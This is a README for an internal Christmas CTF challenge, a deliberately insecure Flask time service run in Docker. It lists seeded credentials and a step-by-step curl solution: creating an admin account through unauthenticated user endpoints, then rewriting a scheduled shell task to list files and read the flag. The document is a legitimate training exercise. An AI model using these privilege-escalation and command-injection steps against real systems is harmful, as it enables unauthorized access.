# CTF Challenge – Security by Obscurity

This repository contains the intentionally insecure Christmas CTF challenge used for our division’s holiday game.  
Participants interact with a small Docker‑hosted API service that contains hidden behavior, missing authentication, and exploitable configuration endpoints.  
Their mission: **discover the hidden flag word stored inside the server.**

---

## Overview

The challenge simulates a poorly secured website showing the current server time with:
- A simple web UI at `/` displaying the current time
- Undocumented API endpoints  
- A `/time` service that reads from a file called `current_time.txt`
- No authentication on user management (`/user` endpoints)
- An "admin-only" task API (`/task` endpoints) with basic auth
- CRON-like background tasks executing arbitrary shell commands  
- A hidden `SUPER_SECRET_CODE_WORD.txt` file containing the final answer  

Participants must enumerate endpoints, gain admin access, overwrite a scheduled task, and finally extract the flag.

This README documents how to run the system and describes the intended solution path.

---

## How to Run the Challenge

### Requirements
- Docker installed
- Docker Compose installed

### Start the service

```bash
docker compose up --build
```

The API becomes available at:

```
http://localhost:8000
```

(Or on EC2: `http://<PUBLIC_IP>:8000`)

---

## API Summary

### Home Page
```
GET /
```
Displays a simple web page showing the current server time, fetched from the `/time` API every second.

### Users
```
GET    /user              (list all users)
GET    /user/{name}       (get specific user)
PUT    /user/{name}       (create/update user)
POST   /user/{name}       (create/update user)
DELETE /user/{name}       (delete user, except admin)
```
Users have:
- `name`
- `role` (user/admin/moderator)
- `password` (masked with `******` on GET)

**No authentication is required for these endpoints.**

Pre-loaded users:
- `admin` (role: admin, password: initialadmin)
- `alice` (role: user, password: alice123)
- `bob` (role: user, password: bob)
- `charlie` (role: moderator, password: charlie789)
- `diana` (role: user, password: dianasreallylongpassword2024)

### Time Service
```
GET /time
```
Returns JSON with the contents of `current_time.txt` and the source filename.

### Tasks (Require Admin Authentication)
```
GET    /task              (list all tasks)
GET    /task/{name}       (get specific task)
PUT    /task/{name}       (create/replace task - requires all fields)
PATCH  /task/{name}       (partially update task)
DELETE /task/{name}       (delete task)
```
These require **Basic Auth** with an admin user.

Tasks have:
- `name`
- `command` (shell command to execute)
- `interval` (seconds between executions)

Pre-loaded tasks:
- **set_time**  
  Runs every 1 second. Executes: `date +%H:%M:%S > current_time.txt`
- **save_logs**  
  Runs every 10 seconds. Executes: `echo ${logs} >> saved_logs.txt`

---

## The Intended Exploit Path (Solution)

### Step-by-Step Exploit

Participants can discover and exploit the following vulnerabilities to extract the flag:

#### 1. Enumerate Endpoints
Start by exploring the web application:
- Visit `http://localhost:8000/` to see the time display page
- Inspect the page source to find a revealing HTML comment
- Use tools like `curl` to discover available endpoints

```bash
# List all users (no auth required!)
curl http://localhost:8000/user

# Get a specific user
curl http://localhost:8000/user/admin

# Try to access tasks (requires auth)
curl http://localhost:8000/task
```

#### 2. Gain Admin Access (Two Approaches)

**Option A: Create a new admin user** (easier)
```bash
curl -X PUT http://localhost:8000/user/hacker \
  -H "Content-Type: application/json" \
  -d '{"name": "hacker", "role": "admin", "password": "password123"}'
```

**Option B: Overwrite the existing admin password**
```bash
curl -X PUT http://localhost:8000/user/admin \
  -H "Content-Type: application/json" \
  -d '{"name": "admin", "role": "admin", "password": "newpassword"}'
```

#### 3. Explore Available Tasks
Now with admin credentials, list all scheduled tasks:
```bash
curl -u hacker:password123 http://localhost:8000/task
```

This reveals the `set_time` task that runs every second.

#### 4. Command Injection via Task Modification
Modify the `set_time` task to execute arbitrary commands and redirect output to `current_time.txt`:

```bash
# List files in the directory
curl -u hacker:password123 -X PATCH http://localhost:8000/task/set_time \
  -H "Content-Type: application/json" \
  -d '{"command": "ls -la > current_time.txt"}'
```

Wait 1 second for the task to execute, then check the output:
```bash
curl http://localhost:8000/time
```

#### 5. Discover the Flag File
The listing will reveal `SUPER_SECRET_CODE_WORD.txt`.

#### 6. Extract the Flag
Modify the task again to read the flag:
```bash
curl -u hacker:password123 -X PATCH http://localhost:8000/task/set_time \
  -H "Content-Type: application/json" \
  -d '{"command": "cat SUPER_SECRET_CODE_WORD.txt > current_time.txt"}'
```

Wait 1 second, then retrieve the flag:
```bash
curl http://localhost:8000/time
```

**Success!** The flag is revealed.

---

## Vulnerabilities Present

This challenge demonstrates several common security vulnerabilities:

1. **Missing Authentication** – User management endpoints have no authentication
2. **Privilege Escalation** – Anyone can create admin users or modify existing user roles
3. **Command Injection** – Tasks execute arbitrary shell commands
4. **Information Disclosure** – HTML comments reveal security concerns
5. **Insufficient Access Control** – Only task modification requires auth, not user modification
6. **No Rate Limiting** – Endpoints can be called repeatedly without restriction

---

## Facilitator Notes

- The flag word is stored in `SUPER_SECRET_CODE_WORD.txt` (copied into the container via Dockerfile)
- This challenge works well for 4–10 people and takes ~15–30 minutes
- Ensure teams have access to `curl`, Postman, or similar HTTP tools
- Observing teams discover the privilege escalation is part of the fun
- The HTML comment in the time page provides a subtle hint about vulnerabilities

---

## Files in This Repository

- `app.py` – Main Flask application with all API endpoints
- `users.py` – User data and password masking utilities
- `tasks.py` – Task scheduler with background thread execution
- `templates/time_page.html` – Frontend HTML page for time display
- `docker-compose.yml` – Docker Compose configuration
- `Dockerfile` – Container build configuration
- `requirements.txt` – Python dependencies (Flask)
- `SUPER_SECRET_CODE_WORD.txt` – Contains the flag
- `current_time.txt` – Overwritten by scheduled tasks  

---

## Have Fun!
This challenge is intentionally insecure and should **never** be deployed to any production environment.  
Use only for internal team-building games.